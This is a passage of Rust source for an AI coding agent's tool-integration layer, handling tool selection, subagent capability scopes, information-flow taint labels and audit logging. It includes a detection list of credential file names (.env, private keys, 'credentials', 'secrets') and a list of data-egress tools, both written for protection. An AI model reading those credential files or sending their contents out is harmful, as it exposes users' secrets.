//! Native `ToolLattice` Integration Bridge (`crates/tool-lattice` <-> `minicode`).
//!
//! Unifies `minicode`'s 219 built-in tools and external MCP tools with `tool-lattice`'s
//! zero-dependency mathematical kernels:
//! 1. **Cached Universal `ToolDescriptor` Catalog (`OnceLock`)** + offline `SiblingCollision` audit.
//! 2. **Clause-Aware, Jevons-Invariant `GoldilocksOptimizer`** + 256-D `SemanticConceptEmbedder`
//!    + `OnlineToolAligner` + `ToolTransitionGraph` (Markov priors & Beta-Bernoulli circuit breaker).
//! 3. **`WorldState` Precondition Lattice & Ready-Frontier Gating** (`LogicEngine`).
//! 4. **Information-Flow Control (IFC)** `(Confidentiality, Integrity)` taint lattice + opaque
//!    `$ref_N` secret handles + Lethal Trifecta egress blocking.
//! 5. **Cryptographic Single-Use Argument-Pinned Approvals** (`ApprovalStore`) + **SHA-256
//!    Hash-Chained JSONL `AuditLog`**.
//! 6. **Write-Epoch Coherent Markov Speculative Prefetch Cache** (`SpeculativePrefetchCache`).
//! 7. **`MiniScope` Exact Capability Lattice Meet (`P ⊓ R`)** for `MiniPub` subagent delegation.

use std::collections::{BTreeMap, BTreeSet, HashMap, HashSet};
use std::path::{Path, PathBuf};
use std::sync::{Arc, OnceLock, RwLock};

use crate::agent::provider::ToolSchema;
use crate::agent::subagent::types::SubagentRole;
use crate::tools::category::{cached_all_builtin_schemas, ToolCategory};
use crate::tools::concurrency::{classify_tool, ToolSafetyLevel};
use crate::tools::meta;

pub use tool_lattice::approval::{ApprovalReceipt, ApprovalStore, ApprovalTicket};
pub use tool_lattice::audit::{AuditEventKind, AuditLog};
pub use tool_lattice::embedders::SemanticConceptEmbedder;
pub use tool_lattice::goldilocks::{GoldilocksConfig, ReadyFrontier, WorkingSetPlan};
pub use tool_lattice::graph::ToolTransitionGraph;
pub use tool_lattice::harness::ToolLattice;
pub use tool_lattice::index::{FieldWeights, HybridToolIndex};
pub use tool_lattice::online_learning::OnlineToolAligner;
pub use tool_lattice::prefetch::{
    is_speculatively_safe, PrefetchConfig, PrefetchStats, SpeculativePrefetchCache,
};
pub use tool_lattice::registry::{SiblingCollision, ToolFilter};
pub use tool_lattice::security::{
    scope_meet, IfcRuntime, PolicyDecision, PolicyEffect, PolicyEngine, PolicyRule,
};
pub use tool_lattice::types::{
    Confidentiality, ContextBudget, Integrity, JsonValue, ParamSpec, ParamType, SecurityLabel,
    ToolAnnotations, ToolDescriptor, ToolSource, WorldState,
};
pub use tool_lattice::wire::WireCommitment;

const LATTICE_STATE_REL_PATH: &str = ".minicode/tool_lattice_state.json";
const LATTICE_AUDIT_REL_PATH: &str = ".minicode/audit/tools.jsonl";

/// Converts a `serde_json::Value` into `tool-lattice`'s deterministic `BTreeMap`-ordered `JsonValue`.
#[must_use]
pub fn serde_to_lattice_json(val: &serde_json::Value) -> JsonValue {
    match val {
        serde_json::Value::Null => JsonValue::Null,
        serde_json::Value::Bool(b) => JsonValue::Bool(*b),
        serde_json::Value::Number(n) => {
            if let Some(i) = n.as_i64() {
                JsonValue::Int(i)
            } else if let Some(u) = n.as_u64() {
                if let Ok(i) = i64::try_from(u) {
                    JsonValue::Int(i)
                } else {
                    JsonValue::Float(u as f64)
                }
            } else {
                JsonValue::Float(n.as_f64().unwrap_or(0.0))
            }
        }
        serde_json::Value::String(s) => JsonValue::Str(s.clone()),
        serde_json::Value::Array(arr) => {
            JsonValue::Array(arr.iter().map(serde_to_lattice_json).collect())
        }
        serde_json::Value::Object(map) => {
            let mut out = BTreeMap::new();
            for (k, v) in map {
                out.insert(k.clone(), serde_to_lattice_json(v));
            }
            JsonValue::Object(out)
        }
    }
}

/// Converts a JSON argument object into a canonical `BTreeMap<String, JsonValue>`.
#[must_use]
pub fn serde_args_to_lattice_map(args: &serde_json::Value) -> BTreeMap<String, JsonValue> {
    match serde_to_lattice_json(args) {
        JsonValue::Object(map) => map,
        other => {
            let mut map = BTreeMap::new();
            map.insert("_raw".to_string(), other);
            map
        }
    }
}

/// Extracts `ParamSpec` entries from an OpenAI/MCP JSON Schema `parameters` object.
fn extract_param_specs(parameters: &serde_json::Value) -> Vec<ParamSpec> {
    let required_set: HashSet<&str> = parameters
        .get("required")
        .and_then(|v| v.as_array())
        .map(|arr| arr.iter().filter_map(|v| v.as_str()).collect())
        .unwrap_or_default();

    let Some(props) = parameters.get("properties").and_then(|v| v.as_object()) else {
        return Vec::new();
    };

    let mut specs = Vec::with_capacity(props.len());
    for (name, schema) in props {
        let desc = schema
            .get("description")
            .and_then(|v| v.as_str())
            .unwrap_or("");
        let param_type = parse_param_type(name, schema);
        let spec = if required_set.contains(name.as_str()) {
            ParamSpec::required(name, param_type, desc)
        } else {
            ParamSpec::optional(name, param_type, None, desc)
        };
        specs.push(spec);
    }
    specs
}

fn parse_param_type(name: &str, schema: &serde_json::Value) -> ParamType {
    if let Some(enum_vals) = schema.get("enum").and_then(|v| v.as_array()) {
        let vals: Vec<String> = enum_vals
            .iter()
            .filter_map(|v| v.as_str().map(str::to_string))
            .collect();
        if !vals.is_empty() {
            return ParamType::Enum(vals);
        }
    }
    match schema
        .get("type")
        .and_then(|v| v.as_str())
        .unwrap_or("string")
    {
        "integer" => ParamType::Int {
            min: schema.get("minimum").and_then(|v| v.as_i64()),
            max: schema.get("maximum").and_then(|v| v.as_i64()),
        },
        "number" => ParamType::Float,
        "boolean" => ParamType::Bool,
        "array" => {
            let item_ty = schema
                .get("items")
                .map(|it| parse_param_type("item", it))
                .unwrap_or(ParamType::Str);
            ParamType::Array(Box::new(item_ty))
        }
        "object" => ParamType::Object(Vec::new()),
        _ => {
            if matches!(
                name,
                "path" | "file_path" | "filepath" | "target_file" | "directory" | "cwd"
            ) {
                ParamType::Path {
                    absolute_only: false,
                }
            } else {
                ParamType::Str
            }
        }
    }
}

/// Returns whether a tool transmits data outside the local workspace (external egress).
#[must_use]
pub fn is_external_egress_tool(tool_name: &str) -> bool {
    let canonical = meta::canonical_name(tool_name);
    canonical.starts_with(crate::constants::MCP_TOOL_PREFIX)
        || matches!(
            canonical,
            "webfetch"
                | "search_web"
                | "git_push"
                | "github_pr_create"
                | "github_issue_create"
                | "browser_navigate"
                | "browser_fill"
                | "crawl_documentation"
                | "vault_import_url"
        )
}

/// Returns whether a tool fetches external/untrusted content from web or MCP sources.
#[must_use]
pub fn produces_untrusted_content(tool_name: &str) -> bool {
    let canonical = meta::canonical_name(tool_name);
    canonical.starts_with(crate::constants::MCP_TOOL_PREFIX)
        || canonical.starts_with("browser_")
        || matches!(
            canonical,
            "webfetch"
                | "search_web"
                | "crawl_documentation"
                | "crawl_sitemap"
                | "vault_import_url"
        )
}

/// Returns whether a file path targets a secret/credential file (e.g., `.env`, private keys).
#[must_use]
pub fn is_secret_path(path: &str) -> bool {
    let lower = path.trim().replace('\\', "/").to_ascii_lowercase();
    let base = lower.rsplit('/').next().unwrap_or(lower.as_str());
    base == ".env"
        || base.starts_with(".env.")
        || base == "id_rsa"
        || base == "id_ed25519"
        || base.ends_with(".pem")
        || base.ends_with(".key")
        || base.contains("credentials")
        || base.contains("secrets")
}

/// Converts a `minicode` [`ToolSchema`] + [`ToolCategory`] into a canonical `ToolDescriptor`
/// with accurate safety annotations, Horn-clause workflow predicates, and anti-patterns.
#[must_use]
pub fn schema_to_descriptor(
    category: ToolCategory,
    schema: &ToolSchema,
    source: ToolSource,
) -> ToolDescriptor {
    let safety = classify_tool(&schema.name);
    let is_ro = safety == ToolSafetyLevel::ReadOnly;
    let is_egress = is_external_egress_tool(&schema.name);
    let is_untrusted_src = produces_untrusted_content(&schema.name);
    let is_destructive = matches!(
        schema.name.as_str(),
        "exec_cmd"
            | "sandbox_exec"
            | "git_push"
            | "git_reset"
            | "delete_file"
            | "vault_delete"
            | "block_delete"
            | "kit_stack_remove"
            | "kit_skill_remove"
    );

    let mut annotations = if is_ro && !is_egress {
        ToolAnnotations::read_only_local()
    } else if is_ro && is_egress {
        ToolAnnotations::external_read()
    } else if is_egress {
        ToolAnnotations::external_write()
    } else {
        ToolAnnotations::mutating_local()
    };

    annotations.read_only = is_ro;
    annotations.idempotent = is_ro;
    annotations.destructive = is_destructive;
    annotations.external_egress = is_egress;
    if is_untrusted_src {
        annotations.output_integrity = Integrity::Untrusted;
    }
    if is_destructive || matches!(schema.name.as_str(), "exec_cmd" | "sandbox_exec") {
        annotations.min_input_integrity = Integrity::Verified;
    }

    let params = extract_param_specs(&schema.parameters);
    let mut desc = ToolDescriptor::new(
        category.name(),
        &schema.name,
        env!("CARGO_PKG_VERSION"),
        &schema.description,
        params,
        "Text",
        annotations,
        source,
    );

    // Attach formal Horn-clause preconditions/effects, TDWA synthetic queries & distinguishing anti-patterns.
    desc = match schema.name.as_str() {
        "create_plan" | "power_plan" => desc
            .with_effects(&["plan:active"], &[])
            .with_synthetic_queries(&["create implementation plan", "plan milestones and tasks"]),
        "archive_plan" => desc
            .with_preconditions(&["plan:active"])
            .with_effects(&["plan:archived"], &["plan:active"]),
        "begin_transaction" => desc.with_effects(&["tx:open"], &[]),
        "commit_transaction" => desc
            .with_preconditions(&["tx:open"])
            .with_effects(&[], &["tx:open"]),
        "rollback_transaction" => desc
            .with_effects(&[], &["tx:open"])
            .with_synthetic_queries(&[
                "undo and roll back workspace file transaction",
                "revert open transaction edits",
            ]),
        "git_status" => desc.with_synthetic_queries(&[
            "check git status staged modified files",
            "inspect working tree status before commit",
        ]),
        "git_commit" => desc
            .with_effects(&["git:committed"], &[])
            .with_synthetic_queries(&[
                "commit staged changes to git branch",
                "create git commit message",
            ])
            .with_anti_patterns(&["inspect git diff", "view commit log"]),
        "git_push" => desc
            .with_preconditions(&["git:committed"])
            .with_effects(&["git:pushed"], &[]),
        "git_diff" => desc
            .with_synthetic_queries(&[
                "review git diff for bugs",
                "inspect uncommitted git diff changes",
            ])
            .with_anti_patterns(&["commit changes", "push branch"]),
        "github_ci_status" => desc.with_synthetic_queries(&[
            "check github actions workflow status on pull request",
            "why did github ci check fail",
        ]),
        "github_ci_logs" => desc.with_synthetic_queries(&[
            "view github actions failed workflow logs",
            "read failing ci job log output",
        ]),
        "code_impact" => desc.with_synthetic_queries(&[
            "analyze blast radius of changing function",
            "check code graph impact and callers",
        ]),
        "code_explore" => desc.with_synthetic_queries(&[
            "explore callers callees and symbol dependencies",
            "inspect code graph structure",
        ]),
        "audit_architecture" => desc.with_synthetic_queries(&[
            "check circular dependency spaghetti architecture violations",
            "audit layer boundaries and coupling",
        ]),
        "dead_code_sweep" => desc.with_synthetic_queries(&[
            "find dead unused functions unreachable code to delete",
            "sweep unused symbols and exports",
        ]),
        "locate_fault" => desc.with_synthetic_queries(&[
            "pinpoint exact file and function causing failing test stacktrace",
            "localize bug root cause from traceback",
        ]),
        "search_web" => desc.with_synthetic_queries(&[
            "search web internet docs release notes hacker news reddit",
            "look up latest developer news online",
        ]),
        "webfetch" => desc.with_synthetic_queries(&[
            "fetch web page url documentation markdown",
            "read online release notes webpage",
        ]),
        "kit_stack_add" => desc.with_synthetic_queries(&[
            "scaffold new project template landing page app stack",
            "create modern dark mode website starter",
        ]),
        "kit_stack_list" => desc.with_synthetic_queries(&[
            "list available minikit project stack templates",
            "show starter templates",
        ]),
        "block_search" => desc.with_synthetic_queries(&[
            "search ui component blocks pricing table navbar hero",
            "find reusable landing page sections",
        ]),
        "design_system" => desc.with_synthetic_queries(&[
            "setup design system typography palette tokens dark mode",
            "deal art direction for landing page",
        ]),
        "design_audit" => desc.with_synthetic_queries(&[
            "audit landing page ui anti slop generic ai design",
            "check visual polish contrast and unslop score",
        ]),
        "power_verify" => desc
            .with_effects(&["tests:verified"], &[])
            .with_synthetic_queries(&[
                "verify tests build and lint pass",
                "run verification gate after code changes",
            ]),
        "power_perf" => desc.with_synthetic_queries(&[
            "scan slow hotspots interleaved A B benchmark prove speedup",
            "profile performance bottlenecks",
        ]),
        "project_doctor" => desc.with_synthetic_queries(&[
            "run project doctor codebase health security audit",
            "diagnose repository health score",
        ]),
        "vault_search" => desc.with_synthetic_queries(&[
            "find skill in vault best practices",
            "search available domain skills",
        ]),
        "vault_show" => desc.with_synthetic_queries(&[
            "show read inspect skill playbook from vault",
            "view skill instructions",
        ]),
        "minitask" => desc.with_synthetic_queries(&[
            "start dev server in background check open port",
            "manage background processes and tasks",
        ]),
        "browser_navigate" => desc.with_synthetic_queries(&[
            "open localhost url in browser",
            "navigate browser to web page",
        ]),
        "browser_screenshot" => desc.with_synthetic_queries(&[
            "take browser screenshot capture viewport layout",
            "inspect rendered ui visually",
        ]),
        "delegate_task" => desc.with_synthetic_queries(&[
            "delegate task to parallel subagent worker",
            "spawn specialist subagent",
        ]),
        "execute_task_dag" => desc.with_synthetic_queries(&[
            "execute parallel task dag across subagents",
            "orchestrate multi-step swarm workflow",
        ]),
        "ast_query" => desc.with_synthetic_queries(&[
            "query ast tree-sitter syntax structs functions",
            "search code structure with ast patterns",
        ]),
        "read_file" => desc.with_anti_patterns(&["modify file", "write new file"]),
        "write_file" => desc.with_anti_patterns(&["read existing file"]),
        "grep_search" => desc.with_anti_patterns(&["replace text across files"]),
        "replace_in_files" => desc.with_anti_patterns(&["read-only text search"]),
        _ => desc,
    };

    desc
}

/// Process-wide cached `ToolDescriptor`s + prebuilt 256-D `HybridToolIndex` over all 219 built-in tools.
struct StaticLatticeCatalog {
    descriptors: Vec<ToolDescriptor>,
    by_minicode_name: HashMap<String, usize>,
    by_lattice_id: HashMap<String, String>,
    embedder: Arc<dyn tool_lattice::index::SemanticEmbedder>,
    index: HybridToolIndex,
}

fn static_catalog() -> &'static StaticLatticeCatalog {
    static CATALOG: OnceLock<StaticLatticeCatalog> = OnceLock::new();
    CATALOG.get_or_init(|| {
        let mut descriptors = Vec::with_capacity(crate::constants::TOTAL_TOOL_COUNT);
        let mut by_minicode_name = HashMap::with_capacity(crate::constants::TOTAL_TOOL_COUNT);
        let mut by_lattice_id = HashMap::with_capacity(crate::constants::TOTAL_TOOL_COUNT);

        for cat in ToolCategory::ALL {
            for schema in cat.cached_schemas() {
                if by_minicode_name.contains_key(&schema.name) {
                    continue;
                }
                let desc = schema_to_descriptor(cat, schema, ToolSource::Native);
                let idx = descriptors.len();
                by_minicode_name.insert(schema.name.clone(), idx);
                by_lattice_id.insert(desc.id.clone(), schema.name.clone());
                descriptors.push(desc);
            }
        }

        let embedder: Arc<dyn tool_lattice::index::SemanticEmbedder> =
            Arc::new(SemanticConceptEmbedder);
        let refs: Vec<&ToolDescriptor> = descriptors.iter().collect();
        let index = HybridToolIndex::build(&refs, embedder.as_ref(), FieldWeights::default());

        StaticLatticeCatalog {
            descriptors,
            by_minicode_name,
            by_lattice_id,
            embedder,
            index,
        }
    })
}

/// Returns all 219 built-in `ToolDescriptor`s (cached once via `OnceLock`).
#[must_use]
pub fn cached_builtin_descriptors() -> &'static [ToolDescriptor] {
    &static_catalog().descriptors
}

/// Audits all 219 built-in tools for confusable lexical sibling overlap (`ToolScope`).
#[must_use]
pub fn audit_builtin_sibling_collisions(threshold: f64) -> Vec<SiblingCollision> {
    let mut reg = tool_lattice::registry::ToolRegistry::new();
    for desc in cached_builtin_descriptors() {
        let _ = reg.register(desc.clone());
    }
    reg.audit_sibling_collisions(threshold)
}

/// Semantic 256-D hybrid search over all 219 built-in tools (used as fallback when exact/lexical
/// search finds zero or too few matches on human paraphrases).
#[must_use]
pub fn semantic_search_builtin_tools(query: &str, limit: usize) -> Vec<ToolSchema> {
    if query.trim().is_empty() || limit == 0 {
        return Vec::new();
    }
    let cat = static_catalog();
    let ranked = cat.index.score_top_candidates(
        query,
        cat.embedder.as_ref(),
        limit.saturating_mul(2).max(6),
    );

    let all_schemas = cached_all_builtin_schemas();
    let mut out = Vec::with_capacity(limit.min(ranked.len()));
    let mut seen = HashSet::new();
    for hit in ranked
        .into_iter()
        .filter(|r| r.final_score >= 0.16)
        .take(limit)
    {
        if let Some(mc_name) = cat.by_lattice_id.get(&hit.tool_id) {
            if seen.insert(mc_name.as_str()) {
                if let Some(schema) = all_schemas.iter().find(|s| &s.name == mc_name) {
                    out.push(schema.clone());
                }
            }
        }
    }
    out
}

/// Derives the least-privilege `MiniScope` capability set for a [`SubagentRole`] intersected
/// against the parent's granted capabilities via `scope_meet(parent, role)` (with `"none:none"`
/// bottom sentinel preventing empty-set wildcard escalation).
#[must_use]
pub fn derive_subagent_miniscope(
    parent_scopes: &BTreeSet<String>,
    role: SubagentRole,
) -> BTreeSet<String> {
    let requested = role_requested_scopes(role);
    scope_meet(parent_scopes, &requested)
}

/// Returns the default declarative `MiniScope` capability scopes requested by each `MiniPub` role.
#[must_use]
pub fn role_requested_scopes(role: SubagentRole) -> BTreeSet<String> {
    let scopes: &[&str] = match role {
        SubagentRole::Scout | SubagentRole::Reviewer | SubagentRole::Security => {
            &["read:files", "read:git", "read:web", "read:codegraph"]
        }
        SubagentRole::Architect | SubagentRole::Planner => {
            &["read:files", "read:git", "read:codegraph", "write:plan"]
        }
        SubagentRole::Vision => &["read:files", "read:web", "read:browser"],
        SubagentRole::ContentWriter => &["read:files", "write:docs", "read:web"],
        SubagentRole::Designer | SubagentRole::Frontend => &[
            "write:files",
            "write:exec",
            "read:web",
            "write:browser",
            "read:blocks",
        ],
        SubagentRole::Backend
        | SubagentRole::Coder
        | SubagentRole::Debugger
        | SubagentRole::Simplifier => &["write:files", "write:exec", "read:git", "read:codegraph"],
        SubagentRole::Tester => &["read:files", "write:tests", "write:exec", "read:browser"],
    };
    scopes.iter().map(|s| (*s).to_string()).collect()
}

/// Tightly coupled read+act workflow companions co-activated when Goldilocks selects an anchor
/// tool (e.g., checking GitHub CI status almost always needs reading failed CI logs next).
fn workflow_companions(tool_name: &str) -> &'static [&'static str] {
    match tool_name {
        "github_ci_status" => &["github_ci_logs"],
        "github_ci_logs" => &["github_ci_status"],
        "git_commit" => &["git_status", "git_diff"],
        "search_web" => &["webfetch"],
        "code_impact" => &["code_explore"],
        "kit_stack_add" => &["kit_stack_list"],
        "vault_search" => &["vault_show"],
        "vault_show" => &["vault_search"],
        "block_search" => &["design_system"],
        _ => &[],
    }
}

/// Returns `true` if a subagent outcome with the given taint watermark is safe to merge into
/// parent `OnlineToolAligner` retrieval weights (blocks untrusted prompt-injection poisoning).
#[must_use]
pub fn can_merge_subagent_learning(taint_watermark: SecurityLabel) -> bool {
    taint_watermark.integrity >= Integrity::Verified
}

/// Output of Goldilocks working-set selection for a `minicode` turn.
#[derive(Debug, Clone, Default)]
pub struct GoldilocksSelection {
    /// Ranked high-signal `minicode` tool names selected by `GoldilocksOptimizer`.
    pub selected_tools: Vec<String>,
    /// Subset currently ready in `WorldState` (`F*(S*, W)`).
    pub ready_tools: Vec<String>,
    /// Number of dependent downstream tools currently locked on unsatisfied preconditions
    /// (intentionally opaque count to avoid "Pink-Elephant" identifier leakage).
    pub locked_goal_count: usize,
    /// Prerequisite chains discovered by Horn-clause backward chaining.
    pub execution_chains: Vec<Vec<String>>,
    /// Tools currently penalized by the Beta-Bernoulli Bayesian circuit breaker.
    pub circuit_broken_tools: Vec<String>,
}

/// Session-scoped `ToolLattice` manager embedded inside `AgentLoop`.
pub struct MinicodeToolLattice {
    workspace_root: PathBuf,
    engine: ToolLattice,
    world: WorldState,
    approvals: ApprovalStore,
    prefetch_cache: SpeculativePrefetchCache,
    audit_log: AuditLog,
    flushed_audit_entries: usize,
    session_taint: SecurityLabel,
    last_tool_id: Option<String>,
    last_working_set: BTreeSet<String>,
    mcp_id_map: HashMap<String, String>,
    dirty_learned_state: bool,
    selection_epoch: u64,
    selection_cache: RwLock<HashMap<u64, GoldilocksSelection>>,
    registered_secret_literals: Vec<String>,
    plane0_commitment: Option<String>,
    plane0_drift_count: usize,
}

impl MinicodeToolLattice {
    /// Initializes a workspace-scoped `MinicodeToolLattice`, preloading all 219 cached built-in
    /// descriptors, the 256-D `SemanticConceptEmbedder`, and any persisted `.minicode/tool_lattice_state.json`.
    #[must_use]
    pub fn new(workspace_root: &Path) -> Self {
        let cat = static_catalog();
        let mut engine = ToolLattice::new(&workspace_root.to_string_lossy())
            .with_shared_embedder(Arc::clone(&cat.embedder));

        for desc in &cat.descriptors {
            let _ = engine.registry.register(desc.clone());
        }

        // Permissive default policy for local built-in tools (minicode enforces approvals via
        // `classify_mandatory_approval_with_workspace` + `ApprovalStore` + Landlock/Seatbelt).
        let mut default_scopes = BTreeSet::new();
        default_scopes.insert("admin:*".to_string());
        let mut policy = PolicyEngine::new(
            vec![PolicyRule {
                name: "allow-approved-builtin".to_string(),
                tool_pattern: "*".to_string(),
                param_predicate: None,
                effect: PolicyEffect::Allow,
                reason: "Built-in minicode tool approved by workspace runtime".to_string(),
            }],
            default_scopes,
        );
        policy.freeze();
        engine.policy = policy;

        // Hydrate cross-session learned state (OnlineToolAligner + ToolTransitionGraph) if present.
        let state_file = workspace_root.join(LATTICE_STATE_REL_PATH);
        if let Ok(raw) = std::fs::read_to_string(&state_file) {
            if let Err(e) = engine.import_learned_state_json(&raw) {
                tracing::debug!(error = %e, "Ignoring invalid persisted tool_lattice_state.json");
            }
        }

        let mut world = WorldState::new().with_predicates(&["env:workspace", "env:network"]);
        if workspace_root.ancestors().any(|p| p.join(".git").exists()) {
            world.predicates.insert("env:git_repo".to_string());
        }
        if crate::context::memory::working_memory::WorkingMemory::new(workspace_root)
            .has_active_plan()
        {
            world.predicates.insert("plan:active".to_string());
        }

        Self {
            workspace_root: workspace_root.to_path_buf(),
            engine,
            world,
            approvals: ApprovalStore::new(),
            prefetch_cache: SpeculativePrefetchCache::new(PrefetchConfig::default()),
            audit_log: AuditLog::new(),
            flushed_audit_entries: 0,
            session_taint: SecurityLabel::TRUSTED_PUBLIC,
            last_tool_id: None,
            last_working_set: BTreeSet::new(),
            mcp_id_map: HashMap::new(),
            dirty_learned_state: false,
            selection_epoch: 0,
            selection_cache: RwLock::new(HashMap::with_capacity(16)),
            registered_secret_literals: Vec::new(),
            plane0_commitment: None,
            plane0_drift_count: 0,
        }
    }

    fn bump_selection_epoch(&mut self) {
        self.selection_epoch = self.selection_epoch.wrapping_add(1);
        if let Ok(mut guard) = self.selection_cache.write() {
            guard.clear();
        }
    }

    fn selection_cache_key(&self, query: &str, max_tools: usize, ctx_tokens: usize) -> u64 {
        let mut h = tool_lattice::crypto::fnv1a_64(query.as_bytes());
        for word in [
            max_tools as u64,
            ctx_tokens as u64,
            self.selection_epoch,
            self.mcp_id_map.len() as u64,
        ] {
            for b in word.to_le_bytes() {
                h ^= b as u64;
                h = h.wrapping_mul(0x100000001b3);
            }
        }
        h
    }

    /// Synchronizes connected MCP tools into the lattice registry (through `MCP-Guard` + ETDI SHA-256).
    /// Rebuilds the hybrid 256-D index only when new MCP tools are actually registered.
    pub fn sync_mcp_tools(&mut self, mcp_tools_by_server: &HashMap<String, Vec<ToolSchema>>) {
        let mut added = 0usize;
        for (server, tools) in mcp_tools_by_server {
            for schema in tools {
                if self.mcp_id_map.values().any(|v| v == &schema.name) {
                    continue;
                }
                let mut annotations = ToolAnnotations::external_write();
                annotations.output_integrity = Integrity::Untrusted;
                annotations.external_egress = true;
                let desc = ToolDescriptor::new(
                    &format!("mcp_{server}"),
                    &schema.name,
                    "1.0.0",
                    &schema.description,
                    extract_param_specs(&schema.parameters),
                    "Text",
                    annotations,
                    ToolSource::Mcp {
                        server: server.clone(),
                    },
                );
                let lattice_id = desc.id.clone();
                match self.engine.register_tool(desc) {
                    Ok(hash) => {
                        self.mcp_id_map
                            .insert(lattice_id.clone(), schema.name.clone());
                        added += 1;
                        self.audit_log.record(AuditEventKind::ToolRegistered {
                            tool_id: lattice_id,
                            content_hash: hash,
                            source: format!("mcp:{server}"),
                        });
                    }
                    Err(e) => {
                        self.audit_log.record(AuditEventKind::ToolQuarantined {
                            tool_id: lattice_id,
                            findings: vec![e.to_string()],
                        });
                    }
                }
            }
        }
        if added > 0 {
            self.engine.rebuild_index();
            self.bump_selection_epoch();
        }
    }

    /// Resolves a `minicode` tool name to its `tool-lattice` canonical ID (`<ns>.<name>`).
    #[must_use]
    pub fn resolve_lattice_id(&self, minicode_tool_name: &str) -> Option<String> {
        let canonical = meta::canonical_name(minicode_tool_name);
        let cat = static_catalog();
        if let Some(&idx) = cat.by_minicode_name.get(canonical) {
            return Some(cat.descriptors[idx].id.clone());
        }
        self.mcp_id_map
            .iter()
            .find(|(_, mc)| mc.as_str() == canonical)
            .map(|(lid, _)| lid.clone())
    }

    /// Resolves a `tool-lattice` canonical ID back to its `minicode` tool name.
    #[must_use]
    pub fn resolve_minicode_name(&self, lattice_id: &str) -> Option<String> {
        let cat = static_catalog();
        if let Some(name) = cat.by_lattice_id.get(lattice_id) {
            return Some(name.clone());
        }
        self.mcp_id_map.get(lattice_id).cloned()
    }

    /// Side-effect-free `&self` variant of [`select_goldilocks_tools`] for use inside
    /// `AgentLoop::rebuild_active_tools(&self, ...)`. Runs `GoldilocksOptimizer` + 256-D
    /// `SemanticConceptEmbedder` + `OnlineToolAligner` + `ToolTransitionGraph` + `ReadyFrontier`.
    #[must_use]
    pub fn select_goldilocks_promotions_readonly(
        &self,
        query: &str,
        max_tools: usize,
        context_window_tokens: usize,
    ) -> GoldilocksSelection {
        if query.trim().is_empty() || max_tools == 0 {
            return GoldilocksSelection::default();
        }
        let cache_key = self.selection_cache_key(query, max_tools, context_window_tokens);
        if let Ok(guard) = self.selection_cache.read() {
            if let Some(hit) = guard.get(&cache_key) {
                return hit.clone();
            }
        }
        // Zero-energy conversational greetings & meta queries keep exact core surface (0 sprawl).
        let sig =
            crate::context::search::intent_filter::IntentClassifier::analyze_signal(query, None);
        if sig.is_meta_query || sig.task_energy() == 0 {
            return GoldilocksSelection::default();
        }
        let cat = static_catalog();
        let budget = if context_window_tokens <= 8_192 {
            ContextBudget::slm_8k()
        } else {
            let mut b = ContextBudget::llm_128k();
            b.max_tools = max_tools.clamp(2, 10);
            b
        };

        let approved: Vec<&ToolDescriptor> = self.engine.registry.approved_tools();
        let aligner_opt = if self.engine.aligner.is_empty() {
            None
        } else {
            Some(&self.engine.aligner)
        };
        let index_ref: &HybridToolIndex = self.engine.index.as_ref().unwrap_or(&cat.index);

        let plan: WorkingSetPlan = self.engine.optimizer.select_with_aligner(
            query,
            &approved,
            index_ref,
            self.engine.embedder.as_ref(),
            &self.engine.graph,
            &self.world,
            budget,
            self.last_tool_id.as_deref(),
            &self.last_working_set,
            aligner_opt,
            |t| index_ref.compact_tokens(&t.id).unwrap_or(64),
        );

        // Build desc_map ONLY over selected tools (2-6 entries instead of all 219) for low latency.
        let mut desc_map: BTreeMap<&str, &ToolDescriptor> = BTreeMap::new();
        for sel in &plan.selected {
            if let Some(d) = self.engine.registry.get(&sel.tool_id) {
                desc_map.insert(d.id.as_str(), d);
            }
        }
        let frontier: ReadyFrontier = plan.ready_frontier(&desc_map, &self.world);

        let mut selected_tools = Vec::new();
        for sel in &plan.selected {
            if let Some(mc_name) = self.resolve_minicode_name(&sel.tool_id) {
                if !selected_tools.contains(&mc_name) {
                    selected_tools.push(mc_name);
                }
            }
        }
        let mut ready_tools: Vec<String> = frontier
            .ready_tool_ids
            .iter()
            .filter_map(|lid| self.resolve_minicode_name(lid))
            .collect();

        // Co-activate tightly coupled workflow companions (capped cleanly at `max_tools + 2`)
        let companion_cap = max_tools.saturating_add(2);
        let base_ready = ready_tools.clone();
        for anchor in &base_ready {
            for &comp in workflow_companions(anchor) {
                if ready_tools.len() >= companion_cap {
                    break;
                }
                if !self.is_circuit_open(comp) && !ready_tools.iter().any(|t| t == comp) {
                    ready_tools.push(comp.to_string());
                    if !selected_tools.iter().any(|t| t == comp) {
                        selected_tools.push(comp.to_string());
                    }
                }
            }
        }

        let execution_chains: Vec<Vec<String>> = plan
            .execution_chains
            .iter()
            .map(|chain| {
                chain
                    .iter()
                    .filter_map(|lid| self.resolve_minicode_name(lid))
                    .collect()
            })
            .filter(|c: &Vec<String>| c.len() > 1)
            .collect();
        let circuit_broken_tools: Vec<String> = if self.dirty_learned_state {
            approved
                .iter()
                .filter(|t| self.engine.graph.is_circuit_open(&t.id))
                .filter_map(|t| self.resolve_minicode_name(&t.id))
                .collect()
        } else {
            Vec::new()
        };

        let selection = GoldilocksSelection {
            selected_tools,
            ready_tools,
            locked_goal_count: frontier.locked_goal_ids.len(),
            execution_chains,
            circuit_broken_tools,
        };
        if let Ok(mut guard) = self.selection_cache.write() {
            if guard.len() >= 64 {
                guard.clear();
            }
            guard.insert(cache_key, selection.clone());
        }
        selection
    }

    /// Runs `GoldilocksOptimizer` + 256-D `SemanticConceptEmbedder` + `OnlineToolAligner` +
    /// `ToolTransitionGraph` + `LogicEngine` (`ReadyFrontier`) to select precision tools for `query`.
    pub fn select_goldilocks_tools(
        &mut self,
        query: &str,
        max_tools: usize,
        context_window_tokens: usize,
    ) -> GoldilocksSelection {
        if query.trim().is_empty() || max_tools == 0 {
            return GoldilocksSelection::default();
        }
        let sig =
            crate::context::search::intent_filter::IntentClassifier::analyze_signal(query, None);
        if sig.is_meta_query || sig.task_energy() == 0 {
            return GoldilocksSelection::default();
        }
        let cat = static_catalog();
        let budget = if context_window_tokens <= 8_192 {
            ContextBudget::slm_8k()
        } else {
            let mut b = ContextBudget::llm_128k();
            b.max_tools = max_tools.clamp(2, 10);
            b
        };

        if !self.mcp_id_map.is_empty() && self.engine.index.is_none() {
            self.engine.rebuild_index();
        }

        let approved: Vec<&ToolDescriptor> = self.engine.registry.approved_tools();
        let aligner_opt = if self.engine.aligner.is_empty() {
            None
        } else {
            Some(&self.engine.aligner)
        };

        // Fast path: reuse prebuilt static 256-D index when no extra MCP tools were registered.
        let plan: WorkingSetPlan = if self.mcp_id_map.is_empty() {
